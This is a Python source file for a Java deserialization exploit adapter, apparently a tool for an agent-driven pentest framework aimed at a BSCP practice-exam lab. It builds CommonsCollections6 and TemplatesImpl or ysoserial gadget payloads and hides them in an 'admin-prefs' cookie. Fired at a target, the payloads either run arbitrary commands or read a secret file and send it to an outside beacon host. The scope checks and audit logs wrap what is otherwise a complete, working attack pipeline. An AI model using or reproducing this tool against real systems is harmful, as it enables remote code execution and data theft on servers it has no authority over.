"""Java 反序列化利用适配器（java-deser）：生成载荷 → 编码 Cookie → 触发目标 → 落证据。

面向 BSCP 练习考场 Stage 3 的 admin-prefs Cookie 反序列化：
- translet 模式：调用 BeanShell 版 TransletGen.bsh（CC6 + TemplatesImpl translet），
  载荷触发后访问信标 /x/alive 并外带 secret_path 文件到 /x/s?d=<secret>；
- command 模式：调用 ysoserial 风格 `java -jar <jar> <gadget> <command>`。

Cookie 格式为 URL 编码的 base64(gzip(Java 序列化字节))。注意触发响应 500 属于
常见现象（translet 触发后的 NPE），真正证据是 exploit server access log 里的
/x/alive 与 /x/s?d=<secret>。
"""

from __future__ import annotations

import base64
import gzip
import http.client
import math
import os
import re
import shutil
import subprocess
import tempfile
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

from camty.adapters.base import RunContext, ToolAdapter, ToolResult
from camty.modules import http_fp
from camty.tools import find_tool

JAVA_MAGIC = b"\xac\xed\x00\x05"
PACKAGE_BSH = Path(__file__).resolve().parent / "translet_gen.bsh"
REPO_ROOT = Path(__file__).resolve().parents[2]
JAR_NAMES = ("utils-bundle.jar", "ysoserial.jar")
MAX_TIMEOUT = 300.0
MAX_BODY_CHARS = 20000
MAX_RESPONSE_BYTES = 5 * 1024 * 1024
METHOD_RE = re.compile(r"^[A-Za-z]+$")
HEADER_NAME_RE = re.compile(r"^[!#$%&'*+\-.^_`|~0-9A-Za-z]+$")


class PayloadGenerationError(RuntimeError):
    pass


def _has_control_chars(value: str) -> bool:
    return any(ord(ch) < 0x20 or ord(ch) == 0x7F for ch in value)


def _jar_candidates(jar_path: str | None = None) -> list[Path]:
    """按优先级列出候选 jar：显式参数 → 环境变量 → 仓库 tools/ → cwd tools/。"""
    out: list[Path] = []

    def add(raw) -> None:
        if not raw:
            return
        path = Path(str(raw)).expanduser()
        if path not in out:
            out.append(path)

    add(jar_path)
    for env_name in ("CAMTY_DESER_JAR", "CAMTY_TOOLS_JAR"):
        add(os.environ.get(env_name))
    for name in JAR_NAMES:
        add(REPO_ROOT / "tools" / name)
    for name in JAR_NAMES:
        add(Path.cwd() / "tools" / name)
    return out


def _resolve_jar(jar_path: str | None = None) -> str | None:
    if jar_path:
        path = Path(str(jar_path)).expanduser()
        return str(path) if path.is_file() else None
    for candidate in _jar_candidates():
        if candidate.is_file():
            return str(candidate)
    return None


def _resolve_java() -> str | None:
    return find_tool("java") or shutil.which("java")


def _load_bsh() -> tuple[bytes | None, str | None]:
    """优先包内 translet_gen.bsh，找不到再回退仓库/cwd scripts/TransletGen.bsh。"""
    if PACKAGE_BSH.is_file():
        return PACKAGE_BSH.read_bytes(), str(PACKAGE_BSH)
    for base in (REPO_ROOT, Path.cwd()):
        fallback = base / "scripts" / "TransletGen.bsh"
        if fallback.is_file():
            return fallback.read_bytes(), str(fallback)
    try:  # zipapp 内包资源无法直接作为文件路径交给 java，读字节后落临时目录
        from importlib import resources

        res = resources.files("camty.adapters").joinpath("translet_gen.bsh")
        if res.is_file():
            return res.read_bytes(), "package:translet_gen.bsh"
    except Exception:  # noqa: BLE001 - 资源探测失败按缺失处理
        pass
    return None, None


def encode_payload(raw: bytes) -> str:
    """gzip → base64 → URL 编码，并立即解码回原始字节自检。"""
    encoded = urllib.parse.quote(
        base64.b64encode(gzip.compress(raw)).decode("ascii"), safe="")
    decoded = gzip.decompress(
        base64.b64decode(urllib.parse.unquote(encoded)))
    if decoded != raw:
        raise ValueError("载荷编码自检失败：解码结果与原始字节不一致")
    return encoded


def decode_payload(encoded: str) -> bytes:
    """URL 解码 → base64 → gzip 解压（测试与诊断用）。"""
    return gzip.decompress(
        base64.b64decode(urllib.parse.unquote(encoded)))


class JavaDeserAdapter(ToolAdapter):
    name = "java-deser"
    description = (
        "Java 反序列化利用：生成序列化载荷（translet=CC6+TemplatesImpl 信标外带，"
        "command=ysoserial 风格命令执行），按 URL 编码的 base64(gzip(payload)) 写入 "
        "Cookie 并触发目标。translet 模式需 beacon_url（外带信标根 URL，同样过 scope），"
        "触发 500 常见但不代表失败，证据看 exploit server access log 的 /x/alive 与 /x/s。"
    )
    requires_confirm = False
    requires_finding = False

    def tool_schema(self) -> dict:
        return {
            "type": "object",
            "properties": {
                "url": {"type": "string", "description": "触发反序列化的目标 URL"},
                "method": {"type": "string", "default": "GET",
                           "description": "HTTP 方法，默认 GET"},
                "cookie_name": {"type": "string", "default": "admin-prefs",
                                "description": "承载载荷的 Cookie 名，默认 admin-prefs"},
                "cookies": {
                    "type": "object",
                    "description": "额外 Cookie 键值（如 {\"session\": \"...\"}），与载荷合并",
                    "additionalProperties": {"type": "string"},
                },
                "headers": {
                    "type": "object",
                    "description": "可选额外请求头",
                    "additionalProperties": {"type": "string"},
                },
                "mode": {
                    "type": "string",
                    "enum": ["translet", "command"],
                    "default": "translet",
                    "description": "translet=CC6+TemplatesImpl 信标外带（默认）；command=ysoserial 命令执行",
                },
                "beacon_url": {
                    "type": "string",
                    "description": "translet 模式必填：外带信标根 URL（exploit server 根）",
                },
                "secret_path": {"type": "string", "default": "/home/carlos/secret",
                                "description": "translet 模式读取的目标文件路径"},
                "command": {"type": "string",
                            "description": "command 模式必填：要执行的命令"},
                "gadget": {"type": "string", "default": "CommonsCollections6",
                           "description": "command 模式 gadget，默认 CommonsCollections6"},
                "jar_path": {"type": "string",
                             "description": "可选：覆盖 payload 生成 jar 路径"},
                "timeout": {"type": "number", "default": 30,
                            "minimum": 0, "maximum": MAX_TIMEOUT,
                            "description": "超时秒数（0 < timeout <= 300），默认 30"},
                "dry_run": {"type": "boolean", "default": False,
                            "description": "true 时只生成编码后的 Cookie 值并落证据，不发请求"},
            },
            "required": ["url"],
        }

    def available(self) -> bool:
        return _resolve_java() is not None and _resolve_jar() is not None

    @staticmethod
    def _audit_args(args: dict) -> dict:
        return {
            "url": str(args.get("url", "") or ""),
            "method": str(args.get("method") or "GET").upper(),
            "mode": str(args.get("mode") or "translet").lower(),
            "cookie_name": str(args.get("cookie_name") or "admin-prefs"),
            "beacon_url": str(args.get("beacon_url") or "") or None,
            "dry_run": bool(args.get("dry_run", False)),
        }

    def _fail(self, ctx: RunContext, args: dict, note: str, **extra) -> ToolResult:
        ctx.audit.record(self.name, self._audit_args(args), ok=False, note=note)
        data = {"ok": False, "error": note}
        data.update(extra)
        return ToolResult(summary=note, data=data)

    @staticmethod
    def _validate_url(raw: str, field: str) -> str:
        if not raw:
            raise ValueError(f"{field} 为空")
        try:
            parts = urllib.parse.urlsplit(raw)
            scheme = parts.scheme.lower()
            hostname = parts.hostname
        except ValueError as exc:
            raise ValueError(f"{field} 非法: {exc}") from exc
        if scheme not in ("http", "https"):
            raise ValueError(f"{field} 不支持的 scheme: {scheme or '(空)'}，仅允许 http/https")
        if not hostname:
            raise ValueError(f"{field} 缺少主机名")
        return raw

    @staticmethod
    def _build_headers(raw_headers, raw_cookies, cookie_name: str, cookie_value: str) -> dict:
        if raw_headers is None:
            raw_headers = {}
        if not isinstance(raw_headers, dict):
            raise ValueError("headers 必须是对象")
        if raw_cookies is None:
            raw_cookies = {}
        if not isinstance(raw_cookies, dict):
            raise ValueError("cookies 必须是对象")
        if not cookie_name or ";" in cookie_name or _has_control_chars(cookie_name):
            raise ValueError(f"非法 cookie_name: {cookie_name!r}")

        headers: dict[str, str] = {}
        header_cookie = ""
        for key, value in raw_headers.items():
            name, val = str(key), str(value)
            if not HEADER_NAME_RE.match(name) or _has_control_chars(val):
                raise ValueError(f"非法请求头: {name}")
            if name.lower() == "cookie":
                header_cookie = val
                continue
            headers[name] = val

        cookie_pairs: dict[str, str] = {}
        if header_cookie:
            for part in header_cookie.split(";"):
                part = part.strip()
                if not part:
                    continue
                if "=" in part:
                    key, val = part.split("=", 1)
                    cookie_pairs[key.strip()] = val.strip()
                else:
                    cookie_pairs[part] = ""
        for key, value in raw_cookies.items():
            name, val = str(key), str(value)
            if not name or ";" in name or _has_control_chars(name) or _has_control_chars(val):
                raise ValueError(f"非法 cookie 项: {name!r}")
            cookie_pairs[name] = val
        cookie_pairs[cookie_name] = cookie_value
        headers["Cookie"] = "; ".join(
            f"{key}={val}" if val != "" else key for key, val in cookie_pairs.items())
        return headers

    @staticmethod
    def _generate(java: str, jar: str, mode: str,
                  beacon_url: str, secret_path: str, command: str,
                  gadget: str, timeout: float) -> tuple[bytes, str, str | None]:
        """在独立临时目录跑载荷生成器，返回 (原始序列化字节, stderr 片段, bsh 来源)。"""
        with tempfile.TemporaryDirectory(prefix="camty-deser-") as tmp:
            if mode == "translet":
                bsh_bytes, bsh_source = _load_bsh()
                if bsh_bytes is None:
                    raise PayloadGenerationError(
                        "找不到 TransletGen.bsh（包内资源与 scripts/TransletGen.bsh 均缺失）")
                bsh_path = Path(tmp) / "translet_gen.bsh"
                bsh_path.write_bytes(bsh_bytes)
                cmd = [java, "-cp", jar, "bsh.Interpreter", str(bsh_path),
                       beacon_url, secret_path]
            else:
                bsh_source = None
                cmd = [java, "-jar", jar, gadget, command]
            try:
                proc = subprocess.run(
                    cmd, cwd=tmp, capture_output=True, timeout=timeout)
            except subprocess.TimeoutExpired as exc:
                raise PayloadGenerationError(
                    f"载荷生成超时（{timeout:g}s）") from exc
            except OSError as exc:
                raise PayloadGenerationError(f"无法启动 java: {exc}") from exc

            stdout = proc.stdout or b""
            stderr_text = (proc.stderr or b"").decode("utf-8", errors="replace")
            if proc.returncode != 0:
                detail = stderr_text.strip()[-800:]
                raise PayloadGenerationError(
                    f"载荷生成失败（rc={proc.returncode}）：{detail or '(无 stderr)'}")
            if not stdout.startswith(JAVA_MAGIC):
                head = stdout[:16].hex()
                raise PayloadGenerationError(
                    f"载荷 stdout 开头不是 Java 序列化 magic ac ed 00 05（实际前 16 字节: "
                    f"{head or '(空)'}）；stderr: {stderr_text.strip()[-400:]}")
            return stdout, stderr_text.strip()[-1000:], bsh_source

    @staticmethod
    def _urllib_request(url: str, method: str, headers: dict,
                        timeout: float):
        try:
            req = urllib.request.Request(url, method=method, headers=headers)
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                raw = resp.read(MAX_RESPONSE_BYTES + 1)
                status = resp.status
                resp_headers = dict(resp.headers.items()) if resp.headers else {}
        except urllib.error.HTTPError as exc:
            raw = exc.read(MAX_RESPONSE_BYTES + 1)
            status = exc.code
            resp_headers = dict(exc.headers.items()) if exc.headers else {}
        truncated = len(raw) > MAX_RESPONSE_BYTES
        if truncated:
            raw = raw[:MAX_RESPONSE_BYTES]
        return raw.decode("utf-8", errors="replace"), int(status), resp_headers, truncated

    def run(self, args: dict, ctx: RunContext) -> ToolResult:
        if not isinstance(args, dict):
            args = {}
        try:
            url = self._validate_url(str(args.get("url", "") or "").strip(), "url")
        except ValueError as exc:
            return self._fail(ctx, args, str(exc))

        method = str(args.get("method") or "GET").strip().upper()
        if not METHOD_RE.match(method):
            return self._fail(ctx, args, f"非法 HTTP 方法: {method}")

        mode = str(args.get("mode") or "translet").strip().lower()
        if mode not in ("translet", "command"):
            return self._fail(ctx, args, f"不支持的 mode: {mode}（仅 translet/command）")

        beacon_url = str(args.get("beacon_url") or "").strip()
        if mode == "translet" and not beacon_url:
            return self._fail(ctx, args, "translet 模式需要 beacon_url")
        if beacon_url:
            try:
                beacon_url = self._validate_url(beacon_url, "beacon_url")
            except ValueError as exc:
                return self._fail(ctx, args, str(exc))

        command = str(args.get("command") or "")
        if mode == "command" and not command.strip():
            return self._fail(ctx, args, "command 模式需要 command")

        secret_path = str(args.get("secret_path") or "/home/carlos/secret")
        gadget = str(args.get("gadget") or "CommonsCollections6").strip()
        cookie_name = str(args.get("cookie_name") or "admin-prefs").strip() or "admin-prefs"
        dry_run = bool(args.get("dry_run", False))

        try:
            timeout = float(args.get("timeout", 30))
        except (TypeError, ValueError):
            return self._fail(ctx, args, f"timeout 非法: {args.get('timeout')!r}")
        if not math.isfinite(timeout) or timeout <= 0 or timeout > MAX_TIMEOUT:
            return self._fail(
                ctx, args, f"timeout 必须在 (0, {MAX_TIMEOUT:g}] 秒内: {args.get('timeout')!r}")

        raw_headers = args.get("headers")
        raw_cookies = args.get("cookies")
        # Cookie 合并校验放在最前，避免生成载荷后才因请求头非法失败
        if raw_headers is not None and not isinstance(raw_headers, dict):
            return self._fail(ctx, args, "headers 必须是对象")
        if raw_cookies is not None and not isinstance(raw_cookies, dict):
            return self._fail(ctx, args, "cookies 必须是对象")

        ctx.scope.require(url)
        if beacon_url:
            ctx.scope.require(beacon_url)

        java = _resolve_java()
        if not java:
            return self._fail(ctx, args, "找不到 java 可执行文件（PATH/工具目录均未发现）")
        jar_path_arg = args.get("jar_path")
        jar = _resolve_jar(str(jar_path_arg).strip() if jar_path_arg else None)
        if not jar:
            if jar_path_arg:
                return self._fail(
                    ctx, args, f"jar_path 指向的文件不存在: {jar_path_arg}")
            return self._fail(
                ctx, args,
                "找不到载荷生成 jar：传 jar_path、设 CAMTY_DESER_JAR/CAMTY_TOOLS_JAR，"
                "或放置 tools/utils-bundle.jar / tools/ysoserial.jar")

        try:
            raw_bytes, diag, bsh_source = self._generate(
                java, jar, mode, beacon_url, secret_path, command, gadget, timeout)
        except PayloadGenerationError as exc:
            return self._fail(ctx, args, str(exc))

        try:
            cookie_value = encode_payload(raw_bytes)
        except Exception as exc:  # noqa: BLE001 - 编码/自检失败统一报错
            return self._fail(ctx, args, f"载荷编码失败: {exc}")

        try:
            headers = self._build_headers(raw_headers, raw_cookies, cookie_name, cookie_value)
        except ValueError as exc:
            return self._fail(ctx, args, str(exc))

        base_ev = [
            f"mode: {mode}",
            f"request: {method} {url}",
            f"cookie_name: {cookie_name}",
            f"payload_size: {len(raw_bytes)} bytes",
            f"encoded_cookie_length: {len(cookie_value)} chars",
            f"cookie_value_prefix_200: {cookie_value[:200]}",
            f"beacon_url: {beacon_url or '(none)'}",
            f"secret_path: {secret_path}" if mode == "translet" else None,
            f"gadget: {gadget}" if mode == "command" else None,
            f"jar: {jar}",
            f"bsh: {bsh_source or '(none)'}",
            f"generator_stderr: {diag}" if diag else None,
        ]
        base_ev = [line for line in base_ev if line is not None]

        if dry_run:
            evidence = ctx.save_evidence(self.name, "\n".join(base_ev + [
                "status: (dry_run，未发送请求)",
            ]))
            ctx.audit.record(
                self.name, self._audit_args(args), ok=True, note="dry_run payload generated")
            return ToolResult(
                summary=(f"dry_run status=未发送；{mode} 载荷已生成：{len(raw_bytes)} 字节，"
                         f"cookie={cookie_name}（编码后 {len(cookie_value)} 字符），"
                         f"beacon={beacon_url or '-'}"),
                data={
                    "ok": True,
                    "status": None,
                    "payload_size": len(raw_bytes),
                    "cookie_name": cookie_name,
                    "mode": mode,
                    "beacon_url": beacon_url or None,
                    "secret_path": secret_path,
                    "cookie_value": cookie_value,
                    "cookie_value_length": len(cookie_value),
                    "cookie_value_prefix": cookie_value[:200],
                    "dry_run": True,
                },
                evidence=evidence,
            )

        status = None
        full_body = ""
        resp_headers: dict | None = None
        resp_truncated = False
        try:
            fetched = http_fp.fetch(url, method=method, headers=headers,
                                    body=None, timeout=timeout)
        except Exception:  # noqa: BLE001 - 指纹层故障回退 urllib
            fetched = None
        if fetched is not None:
            text, status = fetched
            full_body = text.decode("utf-8", errors="replace") if isinstance(text, bytes) else str(text)
            status = int(status) if status is not None else None
        else:
            try:
                full_body, status, resp_headers, resp_truncated = self._urllib_request(
                    url, method, headers, timeout)
            except (urllib.error.URLError, TimeoutError, OSError, ValueError,
                    http.client.HTTPException) as exc:
                ctx.audit.record(
                    self.name, self._audit_args(args), ok=False, note=f"请求失败: {exc}")
                return ToolResult(
                    summary=f"载荷已生成但请求失败: {exc}",
                    data={
                        "ok": False,
                        "error": str(exc),
                        "status": None,
                        "payload_size": len(raw_bytes),
                        "cookie_name": cookie_name,
                        "mode": mode,
                        "beacon_url": beacon_url or None,
                        "secret_path": secret_path,
                    },
                )

        truncated = len(full_body) > MAX_BODY_CHARS
        body_out = full_body[:MAX_BODY_CHARS] if truncated else full_body
        ok = status is not None

        ev_lines = list(base_ev)
        ev_lines.append(f"status: {status}")
        if resp_headers:
            for key, value in resp_headers.items():
                ev_lines.append(f"{key}: {value}")
        if resp_truncated:
            ev_lines.append("note: 响应超过读取上限，已截断")
        ev_lines.append("")
        ev_lines.append(full_body)
        evidence = ctx.save_evidence(self.name, "\n".join(ev_lines))

        ctx.audit.record(
            self.name,
            {**self._audit_args(args), "payload_size": len(raw_bytes),
             "cookie_value_length": len(cookie_value)},
            ok=ok,
            note=f"status={status}",
        )
        return ToolResult(
            summary=(
                f"{mode} -> {method} {url} status={status}；载荷 {len(raw_bytes)} 字节，"
                f"cookie={cookie_name}，beacon={beacon_url or '-'}"
                + ("；500 常见不代表失败，查 access log /x/alive 与 /x/s"
                   if status == 500 and mode == "translet" else "")
            ),
            data={
                "ok": ok,
                "status": status,
                "payload_size": len(raw_bytes),
                "cookie_name": cookie_name,
                "mode": mode,
                "beacon_url": beacon_url or None,
                "secret_path": secret_path,
                "body": body_out,
                "body_truncated": truncated,
                "cookie_value_length": len(cookie_value),
                "headers": resp_headers,
            },
            evidence=evidence,
        )


__all__ = [
    "JavaDeserAdapter",
    "JAVA_MAGIC",
    "encode_payload",
    "decode_payload",
    "PayloadGenerationError",
]
